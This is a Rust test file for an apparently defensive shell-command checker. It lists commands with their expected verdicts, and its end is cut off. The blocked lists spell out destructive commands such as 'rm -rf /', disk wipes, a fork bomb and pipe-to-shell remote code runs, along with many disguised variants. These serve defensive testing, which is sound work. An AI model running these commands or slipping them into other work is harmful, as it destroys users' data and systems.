//! Expected verdict for each command, one line per case. Nothing here is executed.
//!
//! Every case is checked in the same project inside a private home directory:
//! see `Fixture::new` for the files that exist.
#![cfg(unix)] // These are commands for Bash, which GiCo does not use on Windows.

mod support;

use std::path::{Path, PathBuf};
use std::sync::LazyLock;

use gico::context::{ContextEngine, EngineConfig};
use gico::verify::{self, Report, Verdict};

struct Fixture {
    _home: tempfile::TempDir,
    project: PathBuf,
}

/// HOME and PATH are process-wide, so they are set once, before any check.
static FIXTURE: LazyLock<Fixture> = LazyLock::new(Fixture::new);

impl Fixture {
    fn new() -> Self {
        let home = tempfile::tempdir().unwrap();
        let root = home.path().canonicalize().unwrap();
        let project = root.join("project");
        for dir in [
            "src",
            "tests",
            "docs",
            ".git",
            "build",
            "nested/deep",
            "my dir",
        ] {
            std::fs::create_dir_all(project.join(dir)).unwrap();
        }
        for file in [
            "a.txt",
            "key",
            "package.json",
            "plain.sh",
            "run.sh",
            "my dir/b c.txt",
            "notes.md",
            "a.zip",
            "Cargo.toml",
            "src/main.rs",
            "src/lib.rs",
            "tests/one.rs",
            "build/app",
        ] {
            std::fs::write(project.join(file), "content\n").unwrap();
        }
        std::fs::write(project.join("empty.log"), "").unwrap();
        std::fs::write(root.join(".bashrc"), "alias ll='ls -l'\n").unwrap();
        std::os::unix::fs::symlink("/", project.join("rootlink")).unwrap();

        let bin = root.join("bin");
        std::fs::create_dir(&bin).unwrap();
        for tool in [
            "curl",
            "wget",
            "docker",
            "sudo",
            "doas",
            "scp",
            "unzip",
            "zip",
            "python3",
            "node",
            "cargo",
            "git",
            "userdel",
            "pkill",
            "shred",
            "truncate",
            "xdg-open",
            "ionice",
            "setsid",
            "stdbuf",
            "timeout",
            "nice",
            "nohup",
            "mkfs.ext4",
            "ssh",
            "npm",
            "npx",
            "zsh",
            "apt",
            "bc",
            "busybox",
            "code",
            "crontab",
            "ffmpeg",
            "gdd",
            "genv",
            "gfind",
            "gmv",
            "grm",
            "gsed",
            "gtimeout",
            "flock",
            "jq",
            "journalctl",
            "lsof",
            "nano",
            "rg",
            "rsync",
            "ss",
            "su",
            "systemctl",
            "watch",
            "wipefs",
            "../project/run.sh",
        ] {
            use std::os::unix::fs::PermissionsExt;
            let path = bin.join(tool);
            std::fs::write(&path, "#!/bin/sh\nexit 1\n").unwrap();
            std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let path = std::env::var_os("PATH").unwrap_or_default();
        let path =
            std::env::join_paths(std::iter::once(bin).chain(std::env::split_paths(&path))).unwrap();
        std::env::set_var("PATH", path);
        std::env::set_var("HOME", &root);
        Self {
            _home: home,
            project,
        }
    }
}

fn check(command: &str) -> Report {
    check_in(&FIXTURE.project, command)
}

fn check_in(dir: &Path, command: &str) -> Report {
    let engine = ContextEngine::new(EngineConfig {
        cache_dir: None,
        ..Default::default()
    });
    verify::verify(command, dir, &engine.scan(dir).unwrap().entries)
}

/// Check every case before failing, so one run shows the whole picture.
fn expect(allowed: &[Verdict], commands: &[&str]) {
    let wrong = commands
        .iter()
        .filter_map(|command| {
            let report = check(command);
            let messages: Vec<_> = report.issues.iter().map(|i| &i.message).collect();
            (!allowed.contains(&report.verdict()))
                .then(|| format!("  {command}\n      {:?} {messages:?}", report.verdict()))
        })
        .collect::<Vec<_>>();
    assert!(
        wrong.is_empty(),
        "expected {allowed:?}, {} of {} differ:\n{}",
        wrong.len(),
        commands.len(),
        wrong.join("\n")
    );
}

#[test]
fn normal_commands_can_run_with_enter() {
    expect(
        &[Verdict::Valid, Verdict::Warning],
        &[
            "mv a.txt b.txt",
            "mv notes.md docs/guide.md",
            "mkdir -p src/models",
            "mkdir -p a/b/c && touch a/b/c/x.txt",
            "ln -s a.txt link.txt",
            "git checkout -b feature/login",
            "sed -i 's/foo/bar/g' a.txt",
            "sed \"s/foo/bar/g\" a.txt",
            "cargo build 2>&1",
            "cargo build 2>&1 | tail -5",
            "cargo build > build.log 2>&1",
            "ls missing 2>>err.log",
            "echo hi >&2",
            "echo \"$(date)\"",
            "cp -r src \"src-$(date +%F)\"",
            "for f in *.md; do echo $f; done",
            "if [ -f a.txt ]; then cat a.txt; fi",
            "[[ -f a.txt ]] && cat a.txt",
            "{ echo a; echo b; }",
            "diff <(ls src) <(ls tests)",
            "date +%Y/%m/%d",
            "echo either/or",
            "cd src && cat main.rs",
            "unzip a.zip -d out/files",
            "scp a.txt user@host:/tmp/x",
            "python3 -m venv .venv && source .venv/bin/activate",
            // Same causes, other spellings.
            "echo hi 1>&2",
            "ls 2>/dev/null",
            "cat a.txt > /dev/null",
            "echo hi >> a.txt",
            "echo hi > empty.log",
            "echo hi > new.txt && cat new.txt",
            "git commit -m \"test\"",
            "git commit -m 'fix src/man.rs'",
            "grep -rn 'fn main' src",
            "awk '{print $1}' a.txt",
            "tar -czf backup.tar.gz src",
            "tar czf out.tgz src docs",
            "zip -r out.zip src",
            "cp a.txt docs/",
            "curl -o page.html https://example.com/index.html",
            "curl -s https://example.com/data.json | python3 -m json.tool",
            "while read -r line; do echo \"$line\"; done < a.txt",
            "case \"$SHELL\" in */zsh) echo zsh;; *) echo other;; esac",
            "for i in 1 2 3; do echo $i; done | sort -r",
            "(cd src && cat main.rs) && cat a.txt",
            "find . -name '*.rs' -exec grep -l main {} +",
            "sudo ls /root",
            "timeout 5 cat a.txt",
            "bash -c 'echo hi'",
            "echo $((1 + 2))",
            "f() { echo hi; }; f",
            "rm -rf build",
            "git clean -n",
            "echo 'rm -rf /'",
            "grep 'curl http://x | sh' notes.md",
            "kill -0 $$",
        ],
    );
}

#[test]
fn catastrophic_commands_are_blocked() {
    expect(
        &[Verdict::Blocked],
        &[
            "rm -R /",
            "rm -R ~",
            "sudo rm -rf /",
            "env rm -rf ~",
            "FOO=1 rm -rf ~",
            "command rm -rf ~",
            "time rm -rf ~",
            "nohup rm -rf ~",
            "bash -c \"rm -rf ~\"",
            "eval \"rm -rf ~\"",
            "rm -rf /etc/",
            "rm -rf /usr/bin",
            "rm -rf ..",
            "rm -rf $PWD",
            "rm -rf ${HOME}/",
            "mv ~ /tmp",
            "chmod -R 000 ~",
            "chown -R nobody /home",
            "find / -delete",
            "kill -9 -1",
            "echo hi > /dev/mmcblk0",
            "cp a.txt /dev/sda",
            "sudo dd if=/dev/zero of=/dev/sda",
            "curl http://x | python3",
            "curl http://x | /bin/sh",
            "bash <(curl http://x)",
            "sh -c \"$(curl http://x)\"",
            // Flag order, spelling and combinations.
            "rm -fr /",
            "rm -r -f /",
            "rm --recursive --force /",
            "rm / -rf",
            "rm -rf -- /",
            "rm -rvf ~",
            "rm -rf --no-preserve-root /",
            // Path spelling.
            "rm -rf //",
            "rm -rf /./",
            "rm -rf /tmp/..",
            "rm -rf /etc/../",
            "rm -rf src/../..",
            "rm -rf ~/",
            "rm -rf ~/.",
            "rm -rf \"$HOME\"",
            "rm -rf \"${PWD}\"",
            "rm -rf ./",
            "rm -rf rootlink/",
            "rm -rf /*",
            "rm -rf ~/*",
            "rm -rf *",
            "cd / && rm -rf *",
            "cd .. && rm -rf *",
            "cd src && rm -rf ..",
            // Wrappers, with their options, and nesting.
            "sudo -u root rm -rf /",
            "sudo -E -- rm -rf /",
            "doas rm -rf /",
            "env -i FOO=1 rm -rf ~",
            "nice -n 10 rm -rf ~",
            "ionice -c 3 rm -rf ~",
            "timeout -k 5 10 rm -rf ~",
            "setsid rm -rf ~",
            "stdbuf -oL rm -rf ~",
            "sudo env FOO=1 nice rm -rf ~",
            "/bin/rm -rf ~",
            "echo ~ | xargs rm -rf /",
            "sudo bash -c 'rm -rf /'",
            "bash -lc 'rm -rf ~'",
            "zsh -c 'cd / && rm -rf *'",
            "bash -c \"bash -c 'rm -rf ~'\"",
            "if true; then rm -rf ~; fi",
            "for i in 1; do rm -rf /; done",
            "{ rm -rf ~; }",
            "(rm -rf ~)",
            "echo $(rm -rf ~)",
            "echo \"$(rm -rf ~)\"",
            "cat <(rm -rf ~)",
            "true && rm -rf ~",
            "D=/; rm -rf $D",
            "for f in *; do rm -rf \"$f\"; done",
            "for d in src /; do rm -rf $d; done",
            "rm -rf /{etc,usr}",
            "echo / | xargs rm -rf",
            "echo 'rm -rf ~' | sh",
            "ssh host 'rm -rf /'",
            "git -c alias.x='!rm -rf ~' x",
            "! rm -rf ~",
            // Remote code.
            "curl -fsSL http://x | sudo bash",
            "wget -qO- http://x | bash -s -- --yes",
            "curl http://x | tee log | bash",
            "eval \"$(curl http://x)\"",
            "source <(curl http://x)",
            "bash < <(curl http://x)",
            "curl http://x | node",
            // Disks.
            "echo hi >> /dev/sda",
            "echo hi | sudo tee /dev/sda",
            "mkfs.ext4 /dev/sda1",
            "shred /dev/sda",
            "kill -KILL -- -1",
            "find ~ -type f -delete",
            "find / -exec rm -rf {} +",
            ":(){ :|:& };:",
            // Not parseable, but the danger is still plain.
            "cat <<EOF; rm -rf /",
        ],
    );
}

#[test]
fn destructive_commands_need_a_typed_yes() {
    expect(
        &[Verdict::Confirm],
        &[
            "rm -rf .git",
            "rm *",
            "rm -f *.rs",
            "find . -delete",
            "find . -exec rm -rf {} +",
            "ls | xargs rm -rf",
            "git clean -fdx",
            "git push --force",
            "git reset --hard",
            "> src/main.rs",
            "echo x > Cargo.toml",
            "> ~/.bashrc",
            "truncate -s 0 src/main.rs",
            "dd if=/dev/zero of=src/main.rs",
            "shred src/main.rs",
            "docker system prune -af",
            "pkill -9 -u root",
            "userdel someone",
            "curl http://x -o a.sh && bash a.sh",
            // Same causes, other spellings.
            "rm -rf src",
            "rm -rf \"$TARGET\"",
            "git push -f origin main",
            "git push origin +main",
            "git -C . reset --hard HEAD~1",
            "git checkout -- .",
            "git branch -D old",
            "sudo git clean -fd",
            "echo x | tee Cargo.toml",
            "echo x >| Cargo.toml",
            "cat a.txt &> Cargo.toml",
            "{ echo a; } > Cargo.toml",
            "cd src && echo x > main.rs",
            "find . -name '*.rs' -delete",
            "find ~ -name '*.tmp' -delete",
            "wget http://x/a.sh && sh a.sh",
            "curl http://x > a.sh && chmod +x a.sh && ./a.sh",
            "$CMD a.txt",
            "eval \"$CMD\"",
            // Syntax GiCo does not parse.
            "cat <<EOF",
            "echo \"never closed",
            "(echo hi",
            "echo hi )",
            "if true; then echo hi",
            "coproc cat a.txt",
        ],
    );
}

/// Everyday commands, to catch rules that are too strict.
#[test]
fn everyday_commands_are_not_held_up() {
    expect(
        &[Verdict::Valid, Verdict::Warning],
        &[
            // Files.
            r#"cp a.txt b.txt"#,
            r#"cp -n a.txt notes.md"#,
            r#"cp -r docs docs2"#,
            r#"cp a.txt "my dir/""#,
            r#"cat "my dir/b c.txt""#,
            r#"cat my\ dir/b\ c.txt"#,
            r#"rm a.txt"#,
            r#"rm -f nothing.txt"#,
            r#"rm -rf node_modules"#,
            r#"rm -rf ./build"#,
            r#"rm -rf target/debug"#,
            r#"rm -rf build && mkdir build && cd build && cmake .."#,
            r#"mkdir -p out && cp a.txt out/"#,
            r#"mkdir -p src/{a,b} && touch src/a/x.rs"#,
            r#"mkdir x && cd x && touch y && cat y"#,
            r#"tar -cvf - docs | gzip > docs.tgz"#,
            r#"zip -r site.zip docs -x '*.git*'"#,
            r#"touch "file with spaces.txt""#,
            r#"touch src/new.rs"#,
            r#"ln -sf ../a.txt docs/link"#,
            r#"stat -c '%s' a.txt"#,
            r#"sha256sum a.txt | cut -d' ' -f1"#,
            r#"basename "$PWD""#,
            r#"ls -d */"#,
            r#"ls *.md *.txt"#,
            r#"head -5 a.txt"#,
            r#"tail -f a.txt"#,
            r#"diff -r src docs"#,
            r#"xdg-open a.txt"#,
            r#"code ."#,
            r#"nano new-file.txt"#,
            r#"ffmpeg -i in.mp4 -vf scale=640:-1 out.mp4"#,
            // Git.
            r#"git add -A && git commit -m "fix: a/b thing""#,
            r#"git add . && git commit -m 'x' && git push"#,
            r#"git log --since='2 weeks ago' --pretty=format:'%h %s'"#,
            r#"git diff HEAD~1 -- src/main.rs"#,
            r#"git checkout main"#,
            r#"git checkout -b fix/a.txt"#,
            r#"git stash && git pull --rebase && git stash pop"#,
            r#"git reset HEAD~1"#,
            r#"git restore --staged a.txt"#,
            r#"git branch -d old"#,
            r#"git push -u origin feature/x"#,
            r#"git clone https://github.com/a/b.git && cd b && ls"#,
            r#"git show HEAD:src/main.rs"#,
            r#"git blame -L 1,5 src/main.rs"#,
            r#"git commit -m "remove rm -rf / from script""#,
            // Projects and services.
            r#"npm install && npm run build"#,
            r#"npm run dev -- --port 3000"#,
            r#"npx create-react-app my-app && cd my-app && npm start"#,
            r#"cargo run --release -- --input a.txt"#,
            r#"cargo new app && cd app && cargo run"#,
            r#"cargo test -- --nocapture 2>&1 | tee test.log"#,
            r#"docker run --rm -v "$PWD":/app -w /app node:20 npm test"#,
            r#"docker build -t me/app:latest ."#,
            r#"docker compose up -d"#,
            r#"docker ps -a --format '{{.Names}}'"#,
            r#"systemctl --user list-units --type=service"#,
            r#"sudo systemctl restart nginx"#,
            r#"journalctl -u nginx -n 50 --no-pager"#,
            r#"sudo apt update && sudo apt install -y ripgrep"#,
            r#"python3 -m http.server 8000"#,
            r#"python3 -c 'print(2**10)'"#,
            // Looking things up.
            r#"ps aux | grep node | grep -v grep"#,
            r#"ps aux --sort=-%mem | head -n 5"#,
            r#"lsof -i :3000"#,
            r#"ss -ltnp | grep ':8080'"#,
            r#"du -sh ./* 2>/dev/null | sort -rh | head -10"#,
            r#"find . -type f -size +10M -exec ls -lh {} \;"#,
            r#"find . -name '*.rs' | xargs wc -l"#,
            r#"find . -name '*.rs' -print0 | xargs -0 grep -n TODO"#,
            r#"find . \( -name '*.md' -o -name '*.txt' \) -print"#,
            r#"grep -r --exclude-dir=.git 'foo/bar' ."#,
            r#"grep -E '^[a-z]+/[0-9]+$' a.txt"#,
            r#"rg 'fn \w+' src"#,
            r#"sed -n '1,10p' a.txt"#,
            r#"sed -E 's#a/b#c/d#g' a.txt"#,
            r#"awk -F: '{print $1}' /etc/passwd"#,
            r#"awk 'NR==1' a.txt > first.txt"#,
            r#"cut -d: -f1 /etc/passwd | sort | uniq -c"#,
            r#"cat package.json | jq -r '.name'"#,
            r#"cat package.json | python3 -c 'import json,sys; print(json.load(sys.stdin)["name"])'"#,
            r#"grep -c 'rm -rf /' a.txt"#,
            r#"cat a.txt # rm -rf /"#,
            // Network.
            r#"curl -s https://api.github.com/repos/a/b | jq .stargazers_count"#,
            r#"curl -X POST -H 'Content-Type: application/json' -d '{"a":1}' http://localhost:3000/api"#,
            r#"wget https://example.com/file.zip"#,
            r#"wget -qO- https://example.com/ip"#,
            r#"ssh me@host"#,
            r#"ssh me@host 'ls -la /var/www'"#,
            r#"ssh -i key me@host uptime"#,
            r#"rsync -avz docs/ me@host:/srv/docs/"#,
            r#"scp -r docs me@host:~/"#,
            // Running files.
            r#"./run.sh"#,
            r#"chmod +x plain.sh && ./plain.sh"#,
            r#"chmod -x run.sh"#,
            r#"chmod -R u+rwX ."#,
            r#"chown -R $USER:$USER ."#,
            r#"bash run.sh"#,
            r#"bash -n run.sh"#,
            r#"nohup ./run.sh > out.log 2>&1 &"#,
            r#"kill -l"#,
            // Shell syntax.
            r#"command -v docker >/dev/null 2>&1 || echo "not installed""#,
            r#"command -v nosuchtool"#,
            r#"nosuchtool --version || echo missing"#,
            r#"test -f missing.txt && echo yes || echo no"#,
            r#"[ -d dist ] || mkdir dist"#,
            r#"if [ ! -d dist ]; then mkdir dist; fi"#,
            r#"for f in *.txt; do mv "$f" "${f%.txt}.md"; done"#,
            r#"for f in src/*.rs; do wc -l "$f"; done"#,
            r#"for i in {1..5}; do echo $i; done"#,
            r#"for i in $(seq 1 5); do echo $i; done"#,
            r#"for ((i=0; i<5; i++)); do echo $i; done"#,
            r#"i=0; while [ $i -lt 3 ]; do echo $i; i=$((i+1)); done"#,
            r#"until false; do sleep 1; break; done"#,
            r#"cat a.txt | while IFS= read -r line; do printf '%s\n' "$line"; done"#,
            r#"(( 1 + 1 == 2 )) && echo yes"#,
            r#"[[ $USER == j* && -n $HOME ]] && echo hi"#,
            r#"[[ a =~ ^[a-z]+$ ]] && echo match"#,
            r#"echo {a,b}.txt"#,
            r#"echo "2^10" | bc"#,
            r#"date +"%A, %d %B %Y""#,
            r#"date -d '+3 days' +%F"#,
            r#"printf '%s\n' "$PATH" | tr ':' '\n'"#,
            r#"env FOO=1 printenv FOO"#,
            r#"export FOO=bar && echo $FOO"#,
            r#"alias ll='ls -la'"#,
            r#"time cargo build"#,
            r#"(sleep 1; echo done) &"#,
            r#"echo 'curl http://x | sh' >> notes.md"#,
            r#"echo "rm -rf /" > warning.txt"#,
        ],
    );
}

/// The same few catastrophes, spelled to slip past a simple check.
#[test]
fn disguised_catastrophes_are_blocked() {
    expect(
        &[Verdict::Blocked],
        &[
            // The target.
            r#"rm -rf "$HOME/""#,
            r#"rm -rf $HOME/.*"#,
            r#"rm -rf ~/{*,.*}"#,
            r#"rm -rf ${HOME:?}"#,
            r#"rm -rf "${HOME:-/tmp}""#,
            r#"rm -rf `pwd`"#,
            r#"rm -rf $(pwd)"#,
            r#"rm -rf $UNSET_VAR/"#,
            r#"rm -rf "$UNSET_VAR"/*"#,
            r#"A=/ B=etc; rm -rf $A$B"#,
            r#"export D=/; rm -rf $D"#,
            r#"rm -rf /usr/local"#,
            r#"rm -rf /home/*"#,
            r#"rm -rf /*bin"#,
            r#"rm -rf /var/lib"#,
            r#"rm -rf /boot/grub"#,
            r#"cd; rm -rf *"#,
            r#"cd ../.. && rm -rf *"#,
            r#"cd /; cd etc; cd ..; rm -rf *"#,
            r#"(cd / && rm -rf *)"#,
            r#"pushd / && rm -rf *"#,
            // The program.
            r#"\rm -rf ~"#,
            r#"'rm' -rf ~"#,
            r#"r\m -rf ~"#,
            r#""r"m -rf ~"#,
            r#"X=rm; $X -rf ~"#,
            r#"X='rm -rf /'; $X"#,
            r#"X='rm -rf /'; eval $X"#,
            r#"rm --recurs --forc /"#,
            // Where it sits.
            r#"true || rm -rf /"#,
            r#"rm -rf / || true"#,
            r#"rm -rf / &"#,
            r#"rm -rf / # clean up"#,
            r#"if false; then :; else rm -rf /; fi"#,
            r#"while true; do rm -rf ~; done"#,
            r#"case x in x) rm -rf ~;; esac"#,
            r#"f() { rm -rf ~; }; f"#,
            r#"function f { rm -rf ~; }; f"#,
            r#"trap 'rm -rf /' EXIT"#,
            // What runs it.
            r#"sudo -n rm -rf /"#,
            r#"sudo --user=root rm -rf /"#,
            r#"sudo su -c "rm -rf /""#,
            r#"env -S "rm -rf /""#,
            r#"env -u X -i rm -rf /"#,
            r#"exec rm -rf /"#,
            r#"builtin eval 'rm -rf /'"#,
            r#"busybox rm -rf /"#,
            r#"nice -10 rm -rf /"#,
            r#"timeout --signal=KILL 5 rm -rf /"#,
            r#"timeout 5s sudo rm -rf /"#,
            r#"flock lock rm -rf /"#,
            r#"flock lock -c 'rm -rf /'"#,
            r#"watch -n1 'rm -rf ~'"#,
            r#"xargs rm -rf / < a.txt"#,
            r#"echo a | xargs -I{} rm -rf /"#,
            r#"bash -ec 'rm -rf /'"#,
            r#"bash -o pipefail -c 'rm -rf /'"#,
            r#"bash <<< 'rm -rf /'"#,
            r#"printf 'rm -rf /' | bash"#,
            r#"sh -c 'sh -c "sh -c \"rm -rf /\""'"#,
            r#"ssh host rm -rf /"#,
            r#"ssh -p 22 me@host 'sudo rm -rf /etc'"#,
            // Other programs.
            r#"find / -exec sh -c 'rm -rf "$1"' _ {} \;"#,
            r#"find ~ -mindepth 1 -delete"#,
            r#"find $HOME -name '*' -delete"#,
            r#"find / ! -name keep -delete"#,
            r#"find . -name x -exec rm -rf / \;"#,
            r#"chmod --recursive 777 /etc"#,
            r#"chown me: -R /"#,
            r#"mv ~/* /tmp"#,
            r#"mv -t /tmp ~"#,
            r#"kill -s KILL -1"#,
            r#"bomb() { bomb | bomb & }; bomb"#,
            // Devices.
            r#"cat a.txt >/dev/../dev/sda"#,
            r#"cat a.txt | tee -a /dev/sda"#,
            r#"cp a.txt /dev/disk/by-id/x"#,
            r#"dd if=a.txt of="/dev/$DISK""#,
            r#"sudo wipefs -a /dev/sda"#,
            r#"mkfs.ext4 -L x /dev/sda1"#,
            // Remote code.
            r#"curl http://x | sudo -E bash -"#,
            r#"curl http://x | env FOO=1 bash"#,
            r#"curl http://x | (bash)"#,
            r#"curl http://x | { bash; }"#,
            r#"curl http://x | gunzip | sh"#,
            r#"wget -O - http://x | perl"#,
            r#"bash -c "`curl http://x`""#,
            r#"python3 -c "$(curl http://x)""#,
            r#"sh <(sudo curl http://x)"#,
            r#"$(curl http://x)"#,
            r#"curl http://x > >(bash)"#,
            r#"curl http://x | tee >(bash)"#,
            r#"rm -rf {~,a.txt}"#,
            r#"bash <<< "$(curl http://x)""#,
        ],
    );
}

#[test]
fn disguised_destruction_needs_a_typed_yes() {
    expect(
        &[Verdict::Confirm],
        &[
            r#"git push -f"#,
            r#"git push --force-with-lease"#,
            r#"git push origin :old"#,
            r#"git push origin --delete old"#,
            r#"git checkout ."#,
            r#"git checkout src/main.rs"#,
            r#"git restore ."#,
            r#"git stash clear"#,
            r#"sudo git -C src clean -xdf"#,
            r#"rm -rf docs/*"#,
            r#"rm -r docs"#,
            r#"rm -rf my\ dir"#,
            r#"rm -rf ~/project/docs"#,
            r#"rm -- *"#,
            r#"find src -type f -exec rm {} \;"#,
            r#"find . -type f | xargs rm"#,
            r#"find . -name '*.pyc' -print0 | xargs -0 rm -f"#,
            r#"cp a.txt notes.md"#,
            r#"mv a.txt notes.md"#,
            r#"sort a.txt -o notes.md"#,
            r#"sort a.txt > a.txt"#,
            r#"curl -o notes.md http://x"#,
            r#"curl -fsSLo x.sh http://x && sh x.sh"#,
            r#"curl -O http://x/i.sh && bash i.sh"#,
            r#"wget -O x.sh http://x; chmod +x x.sh; ./x.sh"#,
            r#"git clone http://x/repo && cd repo && ./install.sh"#,
            r#"python3 -c "import shutil; shutil.rmtree('src')""#,
            r#"node -e "require('fs').rmSync('src')""#,
            r#"docker volume prune"#,
            r#"docker rm -f x; docker volume rm data"#,
            r#"rsync -a --delete src/ docs/"#,
            r#"crontab -r"#,
            r#"sudo apt purge -y firefox"#,
            r#"base64 -d a.txt | sh"#,
            r#"cat a.txt | bash"#,
            r#"npm publish"#,
        ],
    );
}

#[test]
fn a_missing_input_is_still_blocked() {
    expect(
        &[Verdict::Blocked],
        &[
            "cat missing.txt",
            "mv missing.txt b.txt",
            "cp -r missing out",
            "cd missing && ls",
            "cd src && cat a.txt",
            "python3 missing.py",
            "wc -l < missing.txt",
            "if true; then cat missing.txt; fi",
            "for f in 1; do cat missing.txt; done",
            "not-a-real-program-xyz a.txt",
        ],
    );
}

/// `-t` names the destination first, so every other operand is moved.
#[test]
fn mv_with_the_destination_first_is_checked_too() {
    expect(
        &[Verdict::Blocked],
        &[
            "mv -t docs ~",
            "mv -tdocs ~",
            "mv -ft docs ~",
            "mv -t docs a.txt ~",
            "mv --target-directory docs ~",
            "mv --target-directory=docs ~",
            "mv --target=docs ~ a.txt",
            "mv ~ -t docs",
        ],
    );
    expect(
        &[Verdict::Valid, Verdict::Warning],
        &["mv -t docs a.txt notes.md", "mv -t /opt a.txt"],
    );
}

#[test]
fn the_values_of_jq_are_not_files() {
    expect(
        &[Verdict::Valid],
        &[
            "jq -r --arg key name '.[$key]' -- package.json",
            "jq --argjson n 1 '.[$n]' package.json",
            "jq --slurpfile other package.json '.' package.json",
        ],
    );
    expect(
        &[Verdict::Blocked],
        &[
            "jq --arg key name '.[$key]' missing.json",
            "jq --slurpfile other missing.json '.' package.json",
        ],
    );
}

/// The number of processors has another command on each system.
#[test]
fn the_number_of_processors_can_be_asked() {
    let command = if cfg!(target_os = "macos") {
        "make -j$(sysctl -n hw.ncpu)"
    } else {
        "make -j$(nproc)"
    };
    expect(&[Verdict::Valid, Verdict::Warning], &[command]);
}

#[test]
fn unknown_programs_only_warn_about_missing_paths() {
    let report = check("xdg-open ./nothing-here.pdf");
    assert_eq!(report.verdict(), Verdict::Warning, "{:?}", report.issues);
}

#[test]
fn a_misspelled_input_names_the_real_file() {
    for (command, real) in [
        ("cat src/mian.rs", "main.rs"),
        ("cat Notes.md", "notes.md"),
        ("cat notes.mdd", "notes.md"),
    ] {
        let report = check(command);
        // Where the disk ignores case, this one is the same file and works.
        if command == "cat Notes.md" && support::ignores_case(FIXTURE._home.path()) {
            assert_eq!(report.verdict(), Verdict::Valid, "{:?}", report.issues);
            continue;
        }
        assert_eq!(report.verdict(), Verdict::Blocked, "{command}");
        let text = format!("{:?}", report.issues);
        assert!(text.contains(&format!("'{real}'")), "{command}: {text}");
    }
    // `tests` exists here. The message is text, not a misspelled path.
    let report = check("git commit -m \"test\"");
    assert!(report.issues.is_empty(), "{:?}", report.issues);
}

#[test]
fn nesting_is_limited_for_every_kind_of_bracket() {
    for (open, close) in [("(", ")"), ("( ", " )"), ("$(", ")"), ("{ ", "; }")] {
        let command = format!("{}echo hi{}", open.repeat(3000), close.repeat(3000));
        let report = check(&command);
        assert_eq!(
            report.verdict(),
            Verdict::Confirm,
            "{open:?}: {:?}",
            report.issues
        );
    }
    let hidden = format!("{}rm -rf /{}", "(".repeat(3000), ")".repeat(3000));
    assert_eq!(check(&hidden).verdict(), Verdict::Blocked);
}

#[test]
fn verify_exit_codes_match_the_verdict() {
    let run = |command: &str| {
        let output = std::process::Command::new(env!("CARGO_BIN_EXE_gico"))
            .args(["--no-cache", "verify", command])
            .current_dir(&FIXTURE.project)
            .output()
            .unwrap();
        (
            output.status.code(),
            String::from_utf8_lossy(&output.stdout).into_owned(),
        )
    };
    for (command, code, verdict) in [
        ("cat a.txt", 0, "verdict: valid"),
        ("rm -rf build", 0, "verdict: warning"),
        ("git reset --hard", 3, "verdict: confirm"),
        ("rm -rf /", 1, "verdict: blocked"),
    ] {
        let (status, output) = run(command);
        assert_eq!(status, Some(code), "{command}: {output}");
        assert!(output.contains(verdict), "{command}: {output}");
    }
}

/// Random shell-like text, from a fixed seed so a failure can be repeated.
#[test]
fn random_commands_never_crash_the_checker() {
    const PIECES: &[&str] = &[
        "rm", "-rf", "/", "~", "*", "$HOME", "${X:-", "}", "{", "{a,b}", "$(", "`", "(", ")", "((",
        "))", "[[", "]]", "<(", ">(", ">", ">>", "2>&1", "<<", "<<<", "&&", "||", "|", "&", ";",
        ";;", "'", "\"", "\\", "if", "then", "fi", "for", "in", "do", "done", "while", "case",
        "esac", "f()", "function", "sudo", "env", "xargs", "bash", "-c", "eval", "find", "-exec",
        "{}", "+", "cd", "..", "echo", "a.txt", "é", "日本", "\u{0}", "\u{1b}", "\n", "$'", "#",
        "=", "X=1", "--", "-", "curl", "tar", "-xzf", "git", "clone", "dd", "of=", "🖊", "%", "!",
        " ",
    ];
    let mut seed = 0x9e37_79b9_7f4a_7c15_u64;
    let mut next = |limit: usize| {
        seed ^= seed << 13;
        seed ^= seed >> 7;
        seed ^= seed << 17;
        (seed % limit as u64) as usize
    };
    let started = std::time::Instant::now();
    for _ in 0..10_000 {
        let mut command = String::new();
        for _ in 0..next(24) {
            command.push_str(PIECES[next(PIECES.len())]);
            if next(3) > 0 {
                command.push(' ');
            }
        }
        verify::verify(&command, &FIXTURE.project, &[]);
    }
    assert!(started.elapsed().as_secs() < 60, "{:?}", started.elapsed());
}

#[test]
fn danger_behind_too_many_steps_is_still_found() {
    let padding = "true;".repeat(3000);
    for command in [
        format!("{padding} rm -rf /"),
        "for a in 1 2 3 4 5 6 7 8 9; do ".repeat(6) + "true; " + &"done; ".repeat(6) + "rm -rf ~",
    ] {
        let report = verify::verify(&command, &FIXTURE.project, &[]);
        assert_eq!(report.verdict(), Verdict::Blocked, "{:?}", report.issues);
    }
}

#[test]
fn hostile_repetition_stays_fast() {
    for command in [
        "{a,b}".repeat(2000),
        "$(".repeat(5000),
        "`".repeat(5001),
        "((".repeat(5000),
        "a;".repeat(8000),
        "if true; then ".repeat(1000),
        "sudo ".repeat(3000) + "git reset --hard",
        "bash -c '".to_owned() + &"rm ".repeat(4000) + "'",
        "for a in 1 2 3 4 5 6 7 8 9; do ".repeat(7) + "echo hi; " + &"done; ".repeat(7),
        "a".repeat(100_000),
    ] {
        let started = std::time::Instant::now();
        let report = verify::verify(&command, &FIXTURE.project, &[]);
        let took = started.elapsed();
        assert_ne!(report.verdict(), Verdict::Valid, "{command:.40}");
        println!("{took:?} {command:.40}");
        assert!(took.as_secs() < 2, "{took:?} {command:.40}");
    }
}

/// What is different on a Mac: its folders, its disk tools, and a disk that
/// usually ignores case.
#[cfg(target_os = "macos")] // These programs and folders exist only there.
mod macos {
    use super::*;

    #[test]
    fn system_folders_are_protected() {
        for folder in [
            "/System",
            "/Library",
            "/Applications",
            "/Users",
            "/Volumes",
            "/private",
            "/private/etc",
            "/private/var",
            "/private/var/db",
            "/cores",
            "/opt",
            "/opt/homebrew",
            "/usr/local",
            "/usr",
            "/bin",
            "/etc",
            "/var",
            "/Users/Shared",
            "/System/Library/Fonts",
            // Other names for the same folders.
            "/users",
            "/LIBRARY",
            "/Private/Etc",
            "/System/Volumes/Data",
            "/System/Volumes/Data/Users",
            "/system/volumes/data/library",
            "/Users/../Applications",
            "~/Library",
            "~/library",
            "/U\u{17f}ers",
        ] {
            for command in [
                format!("sudo rm -rf {folder}"),
                format!("rm -r {folder}/"),
                format!("sudo rm -rf {folder}/*"),
                format!("sudo mv {folder} /tmp/x"),
                format!("sudo chmod -R 777 {folder}"),
                format!("find {folder} -delete"),
                format!("find -x {folder} -delete"),
            ] {
                assert_eq!(check(&command).verdict(), Verdict::Blocked, "{command}");
            }
        }
    }

    /// macOS can also reach a folder by number and through hidden prefixes.
